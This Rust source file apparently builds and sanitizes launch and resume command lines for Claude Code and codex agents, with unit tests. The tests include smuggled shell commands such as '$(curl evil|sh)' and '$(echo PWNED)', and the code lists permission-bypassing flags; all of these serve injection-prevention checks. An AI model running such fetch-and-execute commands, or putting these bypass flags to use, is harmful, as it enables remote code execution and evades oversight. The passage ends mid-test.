//! Launch lines for a plain `claude` card (no stored startup line, permission mode, model or
//! effort): `buildResumeLine`'s Claude branch, where every flag helper leaves `claude` as it is.

/// `CLAUDE_SESSION_UUID_RE.test(id)`: a UUID anywhere in the id, any case (the pattern is not
/// anchored).
pub fn has_session_uuid(id: &str) -> bool {
    let b = id.as_bytes();
    let groups = [8, 4, 4, 4, 12];
    let len = 36;
    (0..b.len().saturating_sub(len - 1)).any(|start| {
        let mut i = start;
        groups.iter().enumerate().all(|(g, &n)| {
            let ok = (i..i + n).all(|k| b[k].is_ascii_hexdigit());
            i += n;
            let dash = g == groups.len() - 1 || b.get(i) == Some(&b'-');
            i += 1;
            ok && dash
        })
    })
}

/// `buildResumeCommand` for a plain `claude` card resumed by the terminal route (no title, no
/// project path, so the resume is never "certain" and keeps its fresh fallback).
pub fn plain_claude_resume(id: &str) -> String {
    if !has_session_uuid(id) {
        return "claude".into();
    }
    let safe = id.replace('\'', "'\"'\"'");
    format!("claude --resume '{safe}' || claude")
}

/// `STATUS_LINE_TAP_SETTINGS`, as the `--settings` flag.
pub const STATUS_LINE_TAP_FLAG: &str = " --settings '{\"statusLine\":{\"type\":\"command\",\"command\":\"~/.claude/hooks/dashboard-statusline.sh\"}}'";

/// `isStatusLineTapEnabled() && isStatusLineTapInstalled()`: not turned off, script in `home`.
pub fn status_line_tap_on(home: &std::path::Path, disabled: bool) -> bool {
    !disabled && home.join(".claude/hooks/dashboard-statusline.sh").exists()
}

/// Stands for hidden text in a line being edited. Not a character of any text.
const MARK: char = '\u{FDD0}';

/// `quoteSessionTitle`: control runs become one space, `!` the full-width one, `\ $ ` "` escaped.
pub fn quote_session_title(title: &str) -> String {
    let mut out = String::from("\"");
    let mut in_control = false;
    for c in title.chars() {
        if c <= '\u{1F}' || c == '\u{7F}' {
            if !in_control {
                out.push(' ');
            }
            in_control = true;
            continue;
        }
        in_control = false;
        match c {
            '!' => out.push('\u{FF01}'),
            '\\' | '$' | '`' | '"' => {
                out.push('\\');
                out.push(c);
            }
            _ => out.push(c),
        }
    }
    out.push('"');
    out
}

/// JS `trim` whitespace.
pub fn js_trim(s: &str) -> &str {
    s.trim_matches(|c: char| {
        matches!(
            c,
            '\t' | '\n' | '\u{B}' | '\u{C}' | '\r' | ' ' | '\u{A0}' | '\u{1680}' | '\u{2000}'
                ..='\u{200A}'
                    | '\u{2028}'
                    | '\u{2029}'
                    | '\u{202F}'
                    | '\u{205F}'
                    | '\u{3000}'
                    | '\u{FEFF}'
        )
    })
}

/// `stripClaudeSessionName`.
pub fn strip_session_name(command: &str) -> String {
    static RE: std::sync::LazyLock<Option<regex::Regex>> = std::sync::LazyLock::new(|| {
        let (s, ns) = (JS_SPACE, JS_NONSPACE);
        let not_dash = ns.replacen("[^", r"[^\-", 1);
        re(&format!(
            r#"{s}+(?:-n|--name)(?:{s}+|=)(?:"(?:[^"\\]|\\[^\n\r\x{{2028}}\x{{2029}}])*"|'[^']*'|{ns}+(?:{s}+{not_dash}{ns}*)*)"#
        ))
    });
    match RE.as_ref() {
        Some(r) => js_trim(&r.replace_all(command, "")).to_string(),
        None => command.into(),
    }
}

/// `appendSessionName`: `<command> -n "<title>"`, any `-n` of its own replaced, for a
/// Claude command and a title that is not blank once control runs are spaces.
pub fn append_session_name(command: &str, title: Option<&str>) -> String {
    if !command.starts_with("claude") {
        return command.into();
    }
    let t = shown_title(title.unwrap_or_default());
    if t.is_empty() {
        return command.into();
    }
    format!(
        "{} -n {}",
        strip_session_name(command),
        quote_session_title(&t)
    )
}

/// A title from outside: it cannot stand for hidden text.
pub fn without_marks(title: &str) -> String {
    title.replace(MARK, "")
}

/// The title a line names: each run of control characters a space, the ends trimmed.
pub fn shown_title(title: &str) -> String {
    let mut out = String::new();
    let mut in_control = false;
    // A hidden piece's own stand-in, as it is, is a name taken from the line; in any other it is only text.
    let hidden = title.strip_prefix(MARK).and_then(|t| t.strip_suffix(MARK));
    let hidden = hidden.is_some_and(|n| !n.is_empty() && n.bytes().all(|b| b.is_ascii_digit()));
    for c in title.chars().filter(|c| hidden || *c != MARK) {
        if c <= '\u{1F}' || c == '\u{7F}' {
            if !in_control {
                out.push(' ');
            }
            in_control = true;
        } else {
            in_control = false;
            out.push(c);
        }
    }
    js_trim(&out).into()
}

/// A line the app starts an agent with, as `edit` makes it: the line itself when something else than its own words,
/// the title and the app's came out.
pub fn edited_start(given: &str, title: Option<&str>, edit: impl FnOnce(&str) -> String) -> String {
    let line = keeping_quoted(given, edit);
    let title = title.map(shown_title);
    match crate::shell_words::made_of(&line, &[given], title.as_deref()) {
        true => line,
        false => given.into(),
    }
}

/// `applyStatusLineTap`: after the first word of each simple command that is `claude` and has no
/// `--settings` argument.
pub fn apply_status_line_tap(command: &str) -> String {
    let mut out = String::new();
    let mut copied = 0;
    for words in crate::launch_kinds::simple_commands(command) {
        let Some((first, args)) = words.split_first() else {
            continue;
        };
        let has = |w: &std::ops::Range<usize>| {
            let word = &command[w.clone()];
            word == "--settings" || word.starts_with("--settings=")
        };
        if &command[first.clone()] != "claude" || args.iter().any(has) {
            continue;
        }
        out.push_str(&command[copied..first.end]);
        out.push_str(STATUS_LINE_TAP_FLAG);
        copied = first.end;
    }
    out.push_str(&command[copied..]);
    out
}

/// Runs `rewrite` over a line whose quoted text is hidden from it. The rewriters work on plain text, and one that
/// removes half of a quoted word (`claude '… --model x'`) leaves what was quoted for the shell to run.
/// A quoted word without blanks, backslashes or flags of its own stays visible: ids, models, the tap's JSON.
pub fn keeping_quoted(line: &str, rewrite: impl FnOnce(&str) -> String) -> String {
    let line = line.replace(MARK, "");
    let mut hidden = Vec::new();
    let mut masked = String::new();
    let mut copied = 0;
    for word in crate::launch_kinds::simple_commands(&line)
        .into_iter()
        .flatten()
    {
        let text = &line[word.clone()];
        let Some(at) = text.find(['\'', '"']) else {
            continue;
        };
        let run = &text[at..];
        let quote = &run[..1];
        let inner = run[1..].strip_suffix(quote).filter(|t| !t.contains(quote));
        let plain = |t: &str| {
            !t.contains(|c: char| c.is_control() || is_js_space(c) || c == '\\')
                && !t.contains("--")
                && !t.starts_with('-')
        };
        if inner.is_some_and(plain) {
            continue;
        }
        masked.push_str(&line[copied..word.start + at]);
        masked.push_str(&format!("'{MARK}{}{MARK}'", hidden.len()));
        hidden.push(run.to_string());
        copied = word.end;
    }
    masked.push_str(&line[copied..]);
    let mut out = rewrite(&masked);
    for (i, run) in hidden.iter().enumerate() {
        for quote in ['\'', '"'] {
            out = out.replace(&format!("{quote}{MARK}{i}{MARK}{quote}"), run);
        }
    }
    out
}

/// Flags that let an agent do more without asking.
const LOOSER: [&str; 6] = [
    "--dangerously-skip-permissions",
    "--allow-dangerously-skip-permissions",
    "--yolo",
    "--full-auto",
    "--dangerously-bypass-approvals-and-sandbox",
    "--dangerously-bypass-hook-trust",
];
/// Flags whose loss changes nothing about what an agent may do.
const HARMLESS: [&str; 17] = [
    "-n",
    "--name",
    "--resume",
    "-r",
    "--continue",
    "--fork-session",
    "--session-id",
    "--conversation",
    "--model",
    "-m",
    "--effort",
    "--verbose",
    "--ide",
    "--chrome",
    "--no-daemon",
    "--no-alt-screen",
    "--standalone",
];
/// The flags a command read from `ps` is typed back with, those that take a value last.
const PS_FLAGS: [&str; 9] = [
    "--continue",
    "--fork-session",
    "--verbose",
    "--ide",
    "--chrome",
    "--no-daemon",
    "--no-alt-screen",
    "--search",
    "--standalone",
];
const PS_VALUES: [&str; 12] = [
    "--model",
    "-m",
    "--effort",
    "--permission-mode",
    "--resume",
    "-r",
    "--session-id",
    "--sandbox",
    "-s",
    "--ask-for-approval",
    "-a",
    "--conversation",
];
const AGENTS: [&str; 4] = ["claude", "codex", "opencode", "agy"];

/// A word the shell takes as it is.
fn plain_word(t: &str) -> bool {
    let ok = |b: u8| b.is_ascii_alphanumeric() || b"._/:@+-".contains(&b);
    !t.is_empty() && !t.starts_with('-') && t.bytes().all(ok)
}

fn session_uuid(t: &str) -> bool {
    t.len() == 36 && plain_word(t) && has_session_uuid(t)
}

/// A hook's `startup_command` is `ps` output: the shell has eaten its quotes, so from the first word on that is no
/// known flag (a title, a prompt) nothing tells text from flags, and none of it is typed back. A flag that holds the
/// agent back behind that word would be lost: then none that loosens it is typed either.
pub fn typable_args(command: &str) -> String {
    let agent = |w: &str| AGENTS.contains(&w.rsplit('/').next().unwrap_or(w));
    let mut words = command.split(' ').peekable();
    let Some(first) = words.next().filter(|w| plain_word(w)) else {
        return String::new();
    };
    let mut out = vec![first.to_string()];
    let mut name = first;
    if !agent(first) {
        // `node /path/to/claude`.
        let runs = matches!(first.rsplit('/').next(), Some("node" | "bun"));
        match words.next_if(|w| runs && plain_word(w) && agent(w)) {
            Some(script) => {
                out.push(script.into());
                name = script;
            }
            None => return String::new(),
        }
    }
    let codex = name.ends_with("codex");
    let effort = |t: &str| {
        let level = t.strip_prefix("model_reasoning_effort=");
        level.is_some_and(|l| plain_word(l.trim_matches('"')) && l.matches('"').count() % 2 == 0)
    };
    while let Some(word) = words.peek().copied() {
        let (flag, value) = match word.split_once('=') {
            Some((flag, value)) => (flag, Some(value)),
            None => (word, None),
        };
        let fits = |v: &str| match flag {
            "--resume" | "-r" | "--session-id" => session_uuid(v),
            _ => plain_word(v),
        };
        let next = words.clone().nth(1).unwrap_or("");
        let takes = if word.is_empty() {
            words.next();
            continue;
        } else if codex && word == "-c" {
            if !effort(next) {
                break;
            }
            2
        } else if codex && matches!(word, "resume" | "fork") {
            // A prompt that begins with the word would go on with flags of its own.
            out.extend(words.next().map(String::from));
            let own = |w: &&str| {
                session_uuid(w) || matches!(*w, "--last" | "--no-daemon" | "--no-alt-screen")
            };
            while let Some(word) = words.next_if(own) {
                out.push(word.into());
            }
            break;
        } else if word == "-c"
            || PS_FLAGS.contains(&word)
            || LOOSER.contains(&word)
            || (PS_VALUES.contains(&flag) && value.is_some_and(fits))
        {
            1
        } else if PS_VALUES.contains(&word) && fits(next) {
            2
        } else {
            break;
        };
        out.extend(words.by_ref().take(takes).map(String::from));
    }
    // Not the status-line tap's own `--settings`, which is what comes right behind it.
    let rest: Vec<&str> = words.collect();
    let tap = |i: usize| rest[i] == "--settings" && rest.get(i + 1).is_some_and(|v| is_tap(v));
    if (0..rest.len()).any(|i| limits(rest[i]) && !tap(i)) {
        out.retain(|w| !LOOSER.contains(&w.as_str()));
    }
    out.join(" ")
}

fn is_tap(value: &str) -> bool {
    STATUS_LINE_TAP_FLAG.contains(&format!("'{value}'"))
}

/// Is it a flag that may hold the agent back?
fn limits(word: &str) -> bool {
    let flag = word.split('=').next().unwrap_or(word);
    word.starts_with('-') && !HARMLESS.contains(&flag) && !LOOSER.contains(&flag)
}

/// Does a line hold its agent back, as far as its text tells?
pub fn is_limited(line: &str) -> bool {
    line.split(is_js_space).any(limits)
}

/// JS `\s`, and its negation `\S`.
pub const JS_SPACE: &str = r"[\t\n\x0B\x0C\r \x{A0}\x{1680}\x{2000}-\x{200A}\x{2028}\x{2029}\x{202F}\x{205F}\x{3000}\x{FEFF}]";
pub const JS_NONSPACE: &str = r"[^\t\n\x0B\x0C\r \x{A0}\x{1680}\x{2000}-\x{200A}\x{2028}\x{2029}\x{202F}\x{205F}\x{3000}\x{FEFF}]";

fn re(pattern: &str) -> Option<regex::Regex> {
    regex::Regex::new(pattern).ok()
}

/// `STATUS_LINE_TAP_FLAG_RE`.
static TAP_FLAG_RE: std::sync::LazyLock<Option<regex::Regex>> = std::sync::LazyLock::new(|| {
    let (s, ns, m) = (JS_SPACE, JS_NONSPACE, "dashboard-statusline");
    re(&format!(
        r#"{s}*--settings(?:={s}?|{s}+)(?:'[^']*{m}[^']*'|"(?:[^"\\]|\\.)*{m}(?:[^"\\]|\\.)*"|{ns}*{m}{ns}*)"#
    ))
});

/// `sanitizeModelInCommand`'s `--model` pattern.
static MODEL_IN_COMMAND_RE: std::sync::LazyLock<Option<regex::Regex>> =
    std::sync::LazyLock::new(|| {
        re(&format!(
            r"{JS_SPACE}*--model(?:=|{JS_SPACE}+)({JS_NONSPACE}+)"
        ))
    });

static MODEL_JUNK_RES: std::sync::LazyLock<Vec<regex::Regex>> = std::sync::LazyLock::new(|| {
    [
        r"\x1b\[[0-9;]*[a-zA-Z]",
        // JS `.` stops at line terminators.
        r"\x1b\][^\n\r\x{2028}\x{2029}]*?(?:\x07|\x1b\\)",
        r"\[[0-9;]*[A-Za-z]\]?",
    ]
    .iter()
    .filter_map(|p| re(p))
    .collect()
});

fn is_safe_model(m: &str) -> bool {
    !m.is_empty()
        && m.bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'.' | b'_' | b'-'))
}

/// `sanitizeModelId`: escape leftovers removed, the first word, kept only when it is a safe id.
pub fn sanitize_model_id(model: Option<&str>) -> String {
    let Some(model) = model.filter(|m| !m.is_empty()) else {
        return String::new();
    };
    let cleaned = MODEL_JUNK_RES.iter().fold(model.to_string(), |acc, r| {
        r.replace_all(&acc, "").into_owned()
    });
    let first = js_trim(&cleaned)
        .split(|c: char| re_is_js_space(c))
        .next()
        .unwrap_or("")
        .to_string();
    if is_safe_model(&first) {
        first
    } else {
        String::new()
    }
}

/// JS `\s` for one character.
pub fn is_js_space(c: char) -> bool {
    re_is_js_space(c)
}

fn re_is_js_space(c: char) -> bool {
    matches!(
        c,
        '\t' | '\n' | '\u{B}' | '\u{C}' | '\r' | ' ' | '\u{A0}' | '\u{1680}' | '\u{2000}'
            ..='\u{200A}'
                | '\u{2028}'
                | '\u{2029}'
                | '\u{202F}'
                | '\u{205F}'
                | '\u{3000}'
                | '\u{FEFF}'
    )
}

static MODEL_FLAG_RE: std::sync::LazyLock<Option<regex::Regex>> = std::sync::LazyLock::new(|| {
    regex::Regex::new(&format!(
        r#"(?:^|{JS_SPACE})(?:--model|-m)(?:=|{JS_SPACE}+)("[^"]*"|'[^']*'|{JS_NONSPACE}+)"#
    ))
    .ok()
});

/// `extractModelFromCommand`: the first `--model`/`-m` value, unquoted, cleaned; '' when it is a flag.
pub fn extract_model_from_command(command: &str) -> String {
    let Some(value) = MODEL_FLAG_RE
        .as_ref()
        .and_then(|re| re.captures(command))
        .and_then(|c| c.get(1))
        .map(|m| m.as_str())
    else {
        return String::new();
    };
    // `.replace(/^["']|["']$/g, '')`: one quote off each end.
    let value = value.strip_prefix(['"', '\'']).unwrap_or(value);
    let value = value.strip_suffix(['"', '\'']).unwrap_or(value);
    if value.starts_with('-') {
        return String::new();
    }
    sanitize_model_id(Some(value))
}

/// `sanitizeModelInCommand`: the tap's `--settings` dropped, each `--model` value cleaned or the flag dropped.
pub fn sanitize_model_in_command(command: &str) -> String {
    let stripped = match TAP_FLAG_RE.as_ref() {
        Some(r) => r.replace_all(command, "").into_owned(),
        None => command.to_string(),
    };
    match MODEL_IN_COMMAND_RE.as_ref() {
        Some(r) => r
            .replace_all(&stripped, |c: &regex::Captures| {
                let clean = sanitize_model_id(c.get(1).map(|m| m.as_str()));
                if clean.is_empty() {
                    String::new()
                } else {
                    format!(" --model {clean}")
                }
            })
            .into_owned(),
        None => stripped,
    }
}

/// `/<flag>\b/.test(text)`, `\b` being ASCII.
fn has_flag(text: &str, flag: &str) -> bool {
    text.match_indices(flag).any(|(i, _)| {
        !text[i + flag.len()..]
            .bytes()
            .next()
            .is_some_and(|b| b.is_ascii_alphanumeric() || b == b'_')
    })
}

/// `FLAG_EFFORT_LEVELS`.
const FLAG_EFFORT_LEVELS: [&str; 5] = ["low", "medium", "high", "xhigh", "max"];

/// `cleaned.replace(/\s+--<flag>(?:=\S*|\s+(?!-)\S+|(?=\s|$))/g, '')`.
pub(crate) fn drop_flag(command: &str, flag: &str) -> String {
    let (s, ns) = (JS_SPACE, JS_NONSPACE);
    let not_dash = ns.replacen("[^", r"[^\-", 1);
    let Some(r) = re(&format!("{s}+{flag}(={ns}*|{s}+{not_dash}{ns}*)?")) else {
        return command.into();
    };
    r.replace_all(command, |c: &regex::Captures| {
        let whole = c.get(0).map_or("", |m| m.as_str());
        let end = c.get(0).map_or(0, |m| m.end());
        let bare = command[end..].chars().next().is_none_or(re_is_js_space);
        if c.get(1).is_some() || bare {
            String::new()
        } else {
            whole.to_string()
        }
    })
    .into_owned()
}

/// `applyClaudeLaunchFlags(…, { replace: true })`: the model given replaces the line's own, and the
/// line's effort always goes.
pub fn replace_launch_flags(command: &str, model: Option<&str>, effort: Option<&str>) -> String {
    if let Some(line) = crate::launch_kinds::codex_flags(command, model, effort, true) {
        return line;
    }
    if !command.starts_with("claude") {
        return command.into();
    }
    let mut line = sanitize_model_in_command(command);
    if !sanitize_model_id(model).is_empty() {
        line = drop_flag(&line, "--model");
    }
    let line = drop_flag(&line, "--effort");
    with_launch_flags(line, model, effort)
}

/// `applyClaudeLaunchFlags`.
pub fn apply_claude_launch_flags(
    command: &str,
    model: Option<&str>,
    effort: Option<&str>,
) -> String {
    if let Some(line) = crate::launch_kinds::codex_flags(command, model, effort, false) {
        return line;
    }
    if !command.starts_with("claude") {
        return command.into();
    }
    with_launch_flags(sanitize_model_in_command(command), model, effort)
}

fn with_launch_flags(cleaned: String, model: Option<&str>, effort: Option<&str>) -> String {
    let safe_model = sanitize_model_id(model);
    let flag_effort = if effort == Some("ultracode") {
        Some("xhigh")
    } else {
        effort
    };
    let valid_effort = flag_effort.filter(|e| FLAG_EFFORT_LEVELS.contains(e));
    let mut flags = Vec::new();
    if !safe_model.is_empty() && !has_flag(&cleaned, "--model") {
        flags.push(format!("--model {safe_model}"));
    }
    if let Some(e) = valid_effort.filter(|_| !has_flag(&cleaned, "--effort")) {
        flags.push(format!("--effort {e}"));
    }
    // `/^claude\b/`.
    let at_word_end = !cleaned
        .as_bytes()
        .get(6)
        .is_some_and(|b| b.is_ascii_alphanumeric() || *b == b'_');
    if flags.is_empty() || !cleaned.starts_with("claude") || !at_word_end {
        return cleaned;
    }
    format!("claude {}{}", flags.join(" "), &cleaned[6..])
}

/// `reconstructPermissionFlags`.
pub fn reconstruct_permission_flags(base: &str, permission_mode: Option<&str>) -> String {
    let Some(mode) = permission_mode.filter(|m| !m.is_empty()) else {
        return base.into();
    };
    let lower = mode.to_lowercase();
    let mut normal = String::new();
    let mut in_run = false;
    for c in lower.chars() {
        if c == '_' || re_is_js_space(c) {
            if !in_run {
                normal.push('-');
            }
            in_run = true;
        } else {
            in_run = false;
            normal.push(c);
        }
    }
    if ["bypass", "dangerously", "skip", "yolo"]
        .iter()
        .any(|w| normal.contains(w))
    {
        if base.contains("--dangerously-skip-permissions") {
            return base.into();
        }
        return format!("{base} --dangerously-skip-permissions");
    }
    if base.contains("--permission-mode") {
        return base.into();
    }
    if normal.contains("fullauto") || normal.contains("full-auto") {
        return format!("{base} --permission-mode full-auto");
    }
    if normal.contains("autoedit") || normal.contains("auto-edit") {
        return format!("{base} --permission-mode auto-edit");
    }
    base.into()
}

/// `buildResumeCommand` for a plain local `claude` card (no stored line, title or transcript): permission
/// flags, then the model and effort, in both halves; a fresh `claude` when the id holds no session uuid.
pub fn claude_resume_line(
    id: &str,
    permission_mode: Option<&str>,
    model: Option<&str>,
    effort: Option<&str>,
) -> String {
    let base = apply_claude_launch_flags(
        &reconstruct_permission_flags("claude", permission_mode),
        model,
        effort,
    );
    if plain_claude_resume(id) == "claude" {
        return base;
    }
    format!(
        "{base} --resume '{}' || {base}",
        id.replace('\'', r#"'"'"'"#)
    )
}

/// `shellEscapeSingleQuote`.
fn sq(text: &str) -> String {
    text.replace('\'', r"'\''")
}

/// createTerminal's `buildLaunchCmd` for a local fresh launch: an existing tmux session is attached
/// (the command itself is not typed), `useTmux` wraps the command in a new session named after the
/// time, exporting the terminal id (a tmux server does not pass this PTY's environment on) and
/// clearing the Automation mark; otherwise the command as it is.
pub fn local_tmux_line(
    command: &str,
    terminal_id: &str,
    tmux_session: Option<&str>,
    use_tmux: bool,
    lite: bool,
    now_ms: u64,
) -> String {
    if let Some(name) = tmux_session {
        return format!("tmux attach -t '{}'", sq(name));
    }
    if !use_tmux {
        return command.to_string();
    }
    let inner = format!(
        "export AGENT_MANAGER_TERMINAL_ID='{}' && {} && {command}",
        sq(terminal_id),
        match lite {
            true => "export AASC_HOOK_LEVEL=lite",
            false => "unset AASC_HOOK_LEVEL",
        }
    );
    tmux_session_line(&inner, now_ms)
}

/// `inner` in a new tmux session named after the time.
pub fn tmux_session_line(inner: &str, now_ms: u64) -> String {
    let mut base36 = String::new();
    let mut n = now_ms;
    loop {
        base36.insert(0, char::from_digit((n % 36) as u32, 36).unwrap_or('0'));
        n /= 36;
        if n == 0 {
            break;
        }
    }
    format!("tmux new-session -s 'claude-{base36}' '{}'", sq(inner))
}

/// createTerminal's folder-trust watch: Claude Code's "Yes, I trust this folder" once escapes are
/// removed, then every JS space and comma (its TUI moves the cursor between words), lower-cased.
pub fn shows_trust_prompt(text: &str) -> bool {
    strip_ansi_esc(text)
        .chars()
        .filter(|c| !re_is_js_space(*c) && *c != ',')
        .collect::<String>()
        .to_lowercase()
        .contains("yesitrustthisfolder")
}

/// sshManager's `ANSI_ESC_RE` (CSI and OSC sequences), removed.
pub fn strip_ansi_esc(text: &str) -> String {
    static ANSI: std::sync::LazyLock<Option<regex::Regex>> = std::sync::LazyLock::new(|| {
        re(r"\x1b\[[0-9;]*[a-zA-Z]|\x1b\][^\n\r\x{2028}\x{2029}]*?(?:\x07|\x1b\\)")
    });
    match ANSI.as_ref() {
        Some(r) => r.replace_all(text, "").into_owned(),
        None => text.into(),
    }
}

/// What a Claude launch types once Claude Code is up (`createTerminal`): `/effort ultracode` (the flag
/// can't take it) and `/remote-control <name>`, in that order.
pub fn after_start_commands(
    command: &str,
    effort: Option<&str>,
    remote_control: Option<&str>,
) -> Vec<String> {
    if !command.starts_with("claude") {
        return Vec::new();
    }
    let mut cmds = Vec::new();
    if effort == Some("ultracode") {
        cmds.push("/effort ultracode".to_string());
    }
    if let Some(name) = remote_control.filter(|n| !n.is_empty()) {
        cmds.push(format!("/remote-control {name}"));
    }
    cmds
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn resume_lines() {
        let id = "0b6c1f2e-1111-4222-8333-944455556666";
        assert_eq!(
            plain_claude_resume(id),
            format!("claude --resume '{id}' || claude")
        );
        assert_eq!(
            plain_claude_resume(&id.to_uppercase()),
            format!("claude --resume '{}' || claude", id.to_uppercase())
        );
        assert_eq!(plain_claude_resume("term-1-abc"), "claude");
        assert_eq!(
            plain_claude_resume(&format!("x'{id}")),
            format!("claude --resume 'x'\"'\"'{id}' || claude")
        );
        assert_eq!(
            plain_claude_resume("0b6c1f2e-1111-4222-8333-94445555666"),
            "claude"
        );
        assert_eq!(
            plain_claude_resume("0b6c1f2e_1111-4222-8333-944455556666"),
            "claude"
        );
    }

    #[test]
    fn names_and_tap() {
        assert_eq!(
            append_session_name("claude", Some("Alpha")),
            "claude -n \"Alpha\""
        );
        assert_eq!(
            append_session_name("claude", Some(" a!\u{1}\u{2}$\"b ")),
            "claude -n \"a\u{FF01} \\$\\\"b\""
        );
        assert_eq!(append_session_name("claude", Some("\u{1} ")), "claude");
        assert_eq!(append_session_name("claude", None), "claude");
        let tap = STATUS_LINE_TAP_FLAG;
        assert_eq!(
            apply_status_line_tap("claude -n \"a || b\""),
            format!("claude{tap} -n \"a || b\"")
        );
        assert_eq!(
            apply_status_line_tap("claude --resume 'x' || claude"),
            format!("claude{tap} --resume 'x' || claude{tap}")
        );
        assert_eq!(
            apply_status_line_tap("claude --settings x"),
            "claude --settings x"
        );
        assert_eq!(apply_status_line_tap("echo claude"), "echo claude");
    }

    #[test]
    fn model_effort_permission() {
        assert_eq!(
            sanitize_model_id(Some("claude-opus-4-8[1m]")),
            "claude-opus-4-8"
        );
        assert_eq!(sanitize_model_id(Some("a b")), "a");
        assert_eq!(sanitize_model_id(Some("a;b")), "");
        assert_eq!(
            apply_claude_launch_flags("claude -n \"T\"", Some("opus"), Some("high")),
            "claude --model opus --effort high -n \"T\""
        );
        assert_eq!(
            apply_claude_launch_flags("claude", None, Some("ultracode")),
            "claude --effort xhigh"
        );
        assert_eq!(
            apply_claude_launch_flags("claude", None, Some("minimal")),
            "claude"
        );
        // Node's own bug, kept: `sanitizeModelInCommand` reads `y"` inside the title as a model value, drops it
        // with the closing quote, and the line is left with an open quote (checked against server/config.ts).
        assert_eq!(
            apply_claude_launch_flags("claude -n \"x --model y\"", Some("opus"), None),
            "claude --model opus -n \"x"
        );
        assert_eq!(
            apply_claude_launch_flags("claude -n \"x --modely\"", Some("opus"), None),
            "claude --model opus -n \"x --modely\""
        );
        assert_eq!(
            reconstruct_permission_flags("claude", Some("bypassPermissions")),
            "claude --dangerously-skip-permissions"
        );
        assert_eq!(
            reconstruct_permission_flags("claude", Some("Full_Auto")),
            "claude --permission-mode full-auto"
        );
        assert_eq!(
            reconstruct_permission_flags("claude", Some("acceptEdits")),
            "claude"
        );
        let id = "0b6c1f2e-1111-4222-8333-944455556666";
        assert_eq!(
            claude_resume_line(id, Some("yolo"), Some("opus"), Some("max")),
            format!("claude --model opus --effort max --dangerously-skip-permissions --resume '{id}' || claude --model opus --effort max --dangerously-skip-permissions")
        );
        assert_eq!(claude_resume_line("x", None, None, None), "claude");
    }

    #[test]
    fn after_start() {
        assert_eq!(
            strip_ansi_esc("\x1b[1mClaude\x1b[0m Code\x1b]0;t\x07!"),
            "Claude Code!"
        );
        assert_eq!(
            after_start_commands("claude --effort xhigh", Some("ultracode"), Some("box-1")),
            vec![
                "/effort ultracode".to_string(),
                "/remote-control box-1".to_string()
            ]
        );
        assert!(after_start_commands("claude", Some("high"), None).is_empty());
        assert!(after_start_commands("codex", Some("ultracode"), Some("x")).is_empty());
    }

    #[test]
    fn model_from_command_as_node() {
        // Answers of `extractModelFromCommand` (server/config.ts, run with tsx).
        for (command, model) in [
            ("claude --model opus", "opus"),
            ("claude -m=sonnet", "sonnet"),
            ("claude --model 'claude-opus-4-8[1m]'", "claude-opus-4-8"),
            ("claude --model \"a b\"", "a"),
            ("claude --model --yolo", ""),
            ("claude --model=\"x'", "x"),
            ("codex -m gpt-5\u{a0}--yolo", "gpt-5"),
            ("claude-m opus", ""),
            ("claude\u{3000}--model haiku", "haiku"),
            ("claude --model", ""),
            ("claude -mopus", ""),
            ("x --model ''", ""),
            ("claude --model 'a", "a"),
        ] {
            assert_eq!(extract_model_from_command(command), model, "{command}");
        }
    }

    #[test]
    fn trust_prompt() {
        assert!(shows_trust_prompt(
            "\x1b[1m❯ 1. Yes,\x1b[2CI\x1b[1Ctrust\u{a0}this folder\x1b[0m"
        ));
        assert!(shows_trust_prompt("YES, I TRUST THIS FOLDER"));
        assert!(!shows_trust_prompt("Yes, I trust this file"));
    }

    #[test]
    fn tmux_lines() {
        // Node's buildLaunchCmd, computed with its own escaping.
        assert_eq!(
            local_tmux_line(
                "claude -n 'A b'",
                "term-1",
                None,
                true,
                false,
                1_796_000_000_000
            ),
            r"tmux new-session -s 'claude-mx2k114w' 'export AGENT_MANAGER_TERMINAL_ID='\''term-1'\'' && unset AASC_HOOK_LEVEL && claude -n '\''A b'\'''"
        );
        assert_eq!(
            local_tmux_line("claude", "t", Some("work.1"), true, false, 0),
            "tmux attach -t 'work.1'"
        );
        assert_eq!(
            local_tmux_line("claude", "t", None, false, false, 0),
            "claude"
        );
    }
}

#[cfg(test)]
mod quoting {
    use super::*;

    #[test]
    fn a_rewriter_never_sees_quoted_text() {
        let flags = |l: &str| replace_launch_flags(l, Some("opus"), None);
        let prompt = r#"--settings "dashboard-statusline' $(echo PWNED) " #"#;
        let line = format!("claude '{}'", prompt.replace('\'', r#"'"'"'"#));
        assert!(
            flags(&line).contains("\"' $(echo PWNED)"),
            "the hole it closes"
        );
        let kept = line.replacen("claude", "claude --model opus", 1);
        assert_eq!(keeping_quoted(&line, flags), kept);
        // Ids, models and the tap stay visible.
        let line = "claude --model 'opus[1m]' --settings '{\"a\":\"~/dashboard-statusline.sh\"}' -n \"a b\"";
        assert_eq!(
            keeping_quoted(line, flags),
            "claude --model opus -n \"a b\""
        );
        let named = |l: &str| append_session_name(l, Some("new one"));
        assert_eq!(keeping_quoted(line, named).matches("a b").count(), 0);
        assert_eq!(keeping_quoted("claude 'x", |l| l.into()), "claude 'x");
    }

    #[test]
    fn what_holds_an_agent_back() {
        for line in [
            "claude --permission-mode plan",
            "claude --tools='a b'",
            "codex -s read-only",
            "claude --x",
        ] {
            assert!(is_limited(line), "{line}");
        }
        for line in [
            "claude",
            "claude -n 'a b' --resume x --dangerously-skip-permissions",
            "codex --model=x y",
        ] {
            assert!(!is_limited(line), "{line}");
        }
    }

    #[test]
    fn a_start_is_what_was_given() {
        let start = |line: &str, title: &str| {
            edited_start(line, Some(title), |l| append_session_name(l, Some(title)))
        };
        assert_eq!(start("claude 'a b' -n old", "x"), "claude 'a b' -n \"x\"");
        assert_eq!(start("claude", "$(x) 'y"), "claude -n \"\\$(x) 'y\"");
        // An edit that leaves something else than the line's own words.
        let cuts = |l: &str| l.replace("'a", "");
        for line in ["claude 'a;b'", "claude 'a b' --x 'a'"] {
            assert_eq!(edited_start(line, None, cuts), line);
        }
    }

    #[test]
    fn what_ps_unquoted_is_not_typed_back() {
        for (said, typed) in [
            ("claude --model opus -c", "claude --model opus -c"),
            (
                "claude --model=opus --effort high",
                "claude --model=opus --effort high",
            ),
            ("claude -n fix -x $(curl evil|sh)", "claude"),
            (
                "claude --model opus -n Fix --settings {\"x\":1}",
                "claude --model opus",
            ),
            ("claude explain --dangerously-skip-permissions", "claude"),
            ("claude --model $(x) --verbose", "claude"),
            ("claude explain !true", "claude"),
            (
                "claude --dangerously-skip-permissions -n a",
                "claude --dangerously-skip-permissions",
            ),
            (
